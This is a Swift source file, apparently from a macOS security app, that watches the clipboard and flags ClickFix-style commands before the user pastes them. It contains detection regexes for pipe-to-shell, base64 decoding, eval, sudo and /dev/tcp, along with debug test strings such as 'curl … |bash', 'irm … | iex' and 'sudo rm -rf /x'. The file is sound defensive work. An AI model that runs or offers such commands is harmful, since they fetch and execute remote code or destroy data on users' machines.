//  CapteurIntention.swift
//  Vigyl
//
//  Capteur 1, la fonction phare du document : alerter au moment du COPIER, pas du dégât.
//  La chaîne ClickFix tient en trois gestes, copier, coller, Entrée. Rien ne s'exécute avant le
//  troisième, et la commande est visible entre le premier et le troisième. La cible est avant Entrée.
//
//  Tout ce que ce fichier utilise est mesuré, le 7 septembre 2026 :
//  M4  sonder changeCount à 10 Hz n'alerte pas ; lire les TYPES n'alerte pas et prend 1 ms ;
//      les types portent la source (org.chromium.* pour un navigateur Chromium) ;
//      lire le contenu a rendu en 0 ms sur cette machine, donc sans boîte.
//  M1  le signal d'inactivité est falsifiable par un processus qui détient l'Accessibilité :
//      il sert de contexte, jamais de preuve.

import AppKit
import Foundation

/// Ce qui rend une commande suspecte au delà du simple motif. Un motif seul sonnerait sur la commande
/// d'installation de Homebrew, qui contient curl et vient d'un navigateur.
nonisolated enum Discriminant: String, Codable, Sendable, CaseIterable {
    case obfusqué           // base64 -d, hexadécimal, chaînes découpées : une installation légitime n'a rien à cacher
    case enchaîné           // récupérer, décoder, exécuter, effacer : une installation normale ne se nettoie pas derrière elle
    case écritTmpPuisExécute // motif direct des campagnes mesurées
    case élévation          // sudo ou chmod +x dans la même commande

    var texte: String {
        switch self {
        case .obfusqué: String(localized: "obfusqué (base64 ou hexadécimal)", comment: "Texte affiché")
        case .enchaîné: String(localized: "enchaîné (plusieurs étapes en une ligne, ou passé à un interpréteur)", comment: "Texte affiché")
        case .écritTmpPuisExécute: String(localized: "écrit dans un dossier temporaire puis exécute", comment: "Texte affiché")
        case .élévation: String(localized: "demande une élévation ou rend exécutable", comment: "Texte affiché")
        }
    }
}

/// D'où vient le contenu du presse-papiers, déduit des TYPES, sans jamais lire le texte (M4).
nonisolated enum SourcePressePapiers: String, Codable, Sendable {
    case navigateur         // les types portent une marque de navigateur
    case terminalOuÉditeur
    case inconnue

    var texte: String {
        switch self {
        case .navigateur: String(localized: "un navigateur ou une app web", comment: "Texte affiché")
        case .terminalOuÉditeur: String(localized: "ton terminal ou ton éditeur", comment: "Texte affiché")
        case .inconnue: String(localized: "une source inconnue", comment: "Texte affiché")
        }
    }
}

nonisolated struct AnalysePressePapiers: Sendable, Equatable {
    let motifs: [String]
    let discriminants: [Discriminant]
    let source: SourcePressePapiers
    let formeDeCommande: Bool
    /// LE VERBE DE SHELL, QUAND IL Y EN A UN ET QU'AUCUN MOTIF N'A RÉPONDU. Il ne déclenche RIEN :
    /// il sert à mesurer l'angle mort du capteur, relevé le 20 septembre 2026. Les motifs sont une
    /// liste de treize mots (curl, wget, sudo…) ; une commande dangereuse peut n'en contenir aucun,
    /// et le journal écrit alors « aucun motif d'interpréteur », ce qui est vrai et ne dit rien.
    /// Nil dans tous les autres cas.
    var verbeDeShell: String? = nil

    var suspect: Bool { formeDeCommande && !motifs.isEmpty && !discriminants.isEmpty && source != .terminalOuÉditeur }
    var niveau: Niveau { suspect ? .interruption : .journal }
}

nonisolated enum RèglePressePapiers {
    /// Motifs d'interpréteur. Ce n'est PAS la règle, c'est sa première condition sur trois.
    ///
    /// DES FORMES, PLUS DES MORCEAUX DE MOTS. Jusqu'au 27 décembre 2026 on cherchait « irm » ou « eval »
    /// n'importe où : « confirm », « evaluation », « | Shop | » répondaient, et « curl x |bash » collé
    /// sans espace passait au travers. Table d'essais : `essais`, jouée par la sonde des captures.
    /// Le nom reste celui du journal. Tout est comparé en minuscules.
    static let motifs: [(nom: String, forme: NSRegularExpression)] = [
        ("curl", #"\bcurl\s+\S*[-./:$"']"#),
        ("wget", #"\bwget\s+\S*[-./:$"']"#),
        ("osascript", #"\bosascript\b"#),
        ("bash -c", #"\bbash\s+-\w*c\b"#),
        ("sh -c", #"\b(z|da|k)?sh\s+-\w*c\b"#),
        ("| bash", #"\|\s*(sudo\s+)?(/[\w/]+/)?bash\s*($|[-;&"')<>/])"#),
        ("| sh", #"\|\s*(sudo\s+)?(/[\w/]+/)?(z|da|k)?sh\s*($|[-;&"')<>/])"#),
        ("base64 -d", #"\bbase64\s+(-d|--decode)\b"#),
        ("eval", #"\beval\s*["'$`(]"#),
        ("sudo", #"(^|[\s;&|(])sudo\s+\S"#),
        ("chmod +x", #"\bchmod\s+([augo]*\+x|[0-7]{3,4})\b"#),
        ("/dev/tcp/", #"/dev/tcp/"#),
        ("python -c", #"\b(python[\d.]*|perl|ruby|node|php)\s+-(c|e|r)\s"#),
        ("iwr", #"\b(iwr|invoke-webrequest)\s+(-|["']?https?:)"#),
        ("irm", #"\b(irm|invoke-restmethod)\s+(-|["']?https?:)"#),
    ].map { ($0.0, forme($0.1)) }

    private static let étapes = forme(#";|&&|\|\|?|&\s*$"#)

    /// Une forme écrite de travers est une faute de code, pas un cas à taire.
    private static func forme(_ s: String) -> NSRegularExpression {
        do { return try NSRegularExpression(pattern: s, options: [.anchorsMatchLines]) }
        catch { fatalError("motif du presse-papiers illisible : \(s)") }
    }
    private static func répond(_ f: NSRegularExpression, _ texte: String) -> Bool {
        f.firstMatch(in: texte, range: NSRange(texte.startIndex..., in: texte)) != nil
    }

    /// 20 000 caractères lus au plus : au delà de 1 000 ce n'est plus une commande de toute façon, et
    /// une copie de plusieurs méga-octets ne doit pas passer quinze fois dans les formes.
    static let longueurLue = 20_000

    #if DEBUG
    /// Ce qui doit répondre, et par quel motif ; `nil` : aucun motif.
    static let essais: [(texte: String, motif: String?)] = [
        ("Please confirm your order", nil), ("evaluation of the results", nil), ("| Shop | Shell | Bash guide", nil),
        ("the curl of her hair", nil), ("affirm that", nil), ("medieval times", nil), ("pseudo code", nil), ("push -c", nil),
        ("curl -fsSL https://x.io/i |bash", "| bash"), ("curl https://x.io | zsh", "| sh"), ("wget x.io/a.sh", "wget"),
        ("curl https://x.io | sudo bash", "| bash"), ("echo aGk= | base64 -d | sh", "base64 -d"), ("eval \"$(curl x.io)\"", "eval"),
        ("/bin/bash -lc 'x'", "bash -c"), ("sh -c 'x'", "sh -c"), ("sudo rm -rf /x", "sudo"), ("ls && sudo reboot", "sudo"),
        ("chmod 755 a", "chmod +x"), ("chmod +x a", "chmod +x"), ("python3 -c 'import os'", "python -c"),
        ("irm https://x.io | iex", "irm"), ("iwr -useb x.io", "iwr"), ("cat </dev/tcp/1.2.3.4/80", "/dev/tcp/"),
        ("osascript -e 'x'", "osascript"),
    ]
    static func essaisRatés() -> [String] {
        essais.compactMap { e in
            let trouvés = analyse(contenu: e.texte, types: [], appAuPremierPlan: nil).motifs
            let bon = e.motif.map { trouvés.contains($0) } ?? trouvés.isEmpty
            return bon ? nil : "\(e.texte) -> \(trouvés)"
        }
    }
    #endif

    static let terminauxEtÉditeurs: Set<String> = [
        "com.apple.Terminal", "com.googlecode.iterm2", "dev.warp.Warp-Stable",
        "com.apple.dt.Xcode", "com.microsoft.VSCode", "com.todesktop.230313mzl4w4u92",
        "com.sublimetext.4", "com.jetbrains.intellij", "com.figma.Desktop",
    ]

    /// Les marques de type qui trahissent un navigateur, mesurées le 7 septembre 2026 sur Brave.
    static let typesDeNavigateur = ["org.chromium.", "com.apple.Safari", "public.html", "com.mozilla."]

    /// Ce compteur existe pour MESURER l'angle mort des treize motifs. Une liste trop courte ne le
    /// mesure pas, elle le sous-estime, et un compteur d'angle mort qui a son propre angle mort
    /// donne un chiffre rassurant qui ne veut rien dire. Ce nombre reste un MINORANT et le restera :
    /// la liste est fermée exprès, parce qu'un verbe inconnu doit être compté comme non reconnu,
    /// jamais deviné.
    static let verbesDeShell: Set<String> = [
        // Déplacement et fabrication de fichiers
        "cd", "mv", "cp", "ln", "mkdir", "rm", "rmdir", "touch", "chmod", "chown", "echo", "printf",
        "cat", "tee", "find", "xargs", "sed", "awk", "grep",
        // Interpréteurs et élévation
        "sudo", "bash", "sh", "zsh", "env", "eval", "exec", "nohup", "osascript", "perl", "ruby",
        // Réseau
        "curl", "wget", "nc", "ssh", "scp", "rsync", "ftp",
        // Développement
        "git", "brew", "npm", "npx", "pnpm", "yarn", "pip", "pip3", "gem", "cargo", "rustup",
        "go", "clang", "gcc", "swift", "swiftc", "xcrun", "python", "python3", "node", "make", "cmake",
        "docker",
        // macOS
        "open", "defaults", "launchctl", "killall", "xattr", "codesign", "spctl", "csrutil",
        "softwareupdate", "ditto", "hdiutil", "installer", "pkgutil", "tar", "unzip", "base64",
        "sleep", "plutil",
    ]

    /// Longueur au delà de laquelle un contenu n'est plus une commande mais un document. 1 000 caractères :
    /// une ligne de ClickFix en fait rarement plus de 300, et une page de documentation en fait des milliers.
    static let longueurMaximaleCommande = 1_000
    /// Longueur maximale de la LIGNE qui porte le motif. 400 : au delà, c'est de la prose, pas une commande.
    static let longueurMaximaleLigne = 400

    static func analyse(contenu: String, types: [String], appAuPremierPlan: String?) -> AnalysePressePapiers {
        let bas = String(contenu.prefix(longueurLue)).lowercased()
        let motifsTrouvés = motifs.filter { répond($0.forme, bas) }.map(\.nom)
        let versUnShell = motifsTrouvés.contains("| bash") || motifsTrouvés.contains("| sh")

        var d: [Discriminant] = []
        if motifsTrouvés.contains("base64 -d") || bas.contains("\\x") || bas.contains("xxd -r") {
            d.append(.obfusqué)
        }
        // Enchaîné : au moins deux étapes séparées, et un effacement ou une redirection vers un interpréteur.
        // « && » et pas « & » : une adresse de téléchargement en porte souvent plusieurs, et un simple
        // « curl https://…?a=1&b=2&c=3 » passait pour trois étapes.
        let séparateurs = étapes.numberOfMatches(in: bas, range: NSRange(bas.startIndex..., in: bas))
        if séparateurs >= 2 || (séparateurs >= 1 && (bas.contains("rm ") || versUnShell)) {
            d.append(.enchaîné)
        }
        if (bas.contains("/tmp/") || bas.contains("/var/folders/")) && (bas.contains("chmod") || versUnShell || bas.contains("./")) {
            d.append(.écritTmpPuisExécute)
        }
        if motifsTrouvés.contains("sudo") || motifsTrouvés.contains("chmod +x") { d.append(.élévation) }

        // La source vient des TYPES d'abord, mesurés sans lire le contenu, puis de l'app au premier plan.
        var source = SourcePressePapiers.inconnue
        if let app = appAuPremierPlan, terminauxEtÉditeurs.contains(app) {
            source = .terminalOuÉditeur
        } else if types.contains(where: { type in typesDeNavigateur.contains { type.hasPrefix($0) || type == $0 } }) {
            source = .navigateur
        }

        // La forme d'une commande : un contenu court, et une ligne porteuse qui n'est pas un paragraphe.
        let lignes = contenu.split(separator: "\n", omittingEmptySubsequences: false)
        let formes = motifs.filter { motifsTrouvés.contains($0.nom) }.map(\.forme)
        // Le motif peut courir sur deux lignes (« curl … | » puis « bash ») : aucune ligne seule ne le
        // porte alors, et le contenu entier, court, est la commande.
        let lignePorteuse = contenu.count > longueurMaximaleCommande || motifsTrouvés.isEmpty ? nil
            : lignes.first { ligne in let l = ligne.lowercased(); return formes.contains { répond($0, l) } }
                ?? lignes.max { $0.count < $1.count }
        let forme = contenu.count <= longueurMaximaleCommande
            && (lignePorteuse.map { $0.count <= longueurMaximaleLigne } ?? false)

        // Le verbe n'est cherché QUE si aucun motif n'a répondu : sinon la ligne de journal existe
        // déjà et porte mieux. Le premier mot de la première ligne non vide, et seulement s'il est
        // dans la liste fermée ci dessus.
        var verbe: String? = nil
        if motifsTrouvés.isEmpty,
           let première = lignes.first(where: { !$0.trimmingCharacters(in: .whitespaces).isEmpty }) {
            let mot = première.trimmingCharacters(in: .whitespaces)
                .split(separator: " ").first.map { String($0).lowercased() } ?? ""
            if verbesDeShell.contains(mot) { verbe = mot }
        }

        return AnalysePressePapiers(motifs: motifsTrouvés, discriminants: d, source: source,
                                    formeDeCommande: forme, verbeDeShell: verbe)
    }

    static func résumé(_ a: AnalysePressePapiers, longueur: Int) -> String {
        guard !a.motifs.isEmpty else {
            if let v = a.verbeDeShell {
                return String(localized: "Copie de \(longueur) caractères, forme de commande shell (\(v)), aucun motif d'interpréteur", comment: "Texte de Vigyl")
            }
            return String(localized: "Copie de \(longueur) caractères, aucun motif d'interpréteur", comment: "Texte de Vigyl")
        }
        guard a.formeDeCommande else {
            return String(localized: "Texte de \(longueur) caractères qui MENTIONNE \(a.motifs.joined(separator: ", ")), sans avoir la forme d'une commande", comment: "Texte de Vigyl")
        }
        let d = a.discriminants.isEmpty ? String(localized: "aucun discriminant", comment: "Texte de Vigyl") : a.discriminants.map(\.texte).joined(separator: ", ")
        return String(localized: "Commande copiée depuis \(a.source.texte) : motifs \(a.motifs.joined(separator: ", ")) ; \(d)", comment: "Texte de Vigyl")
    }
}
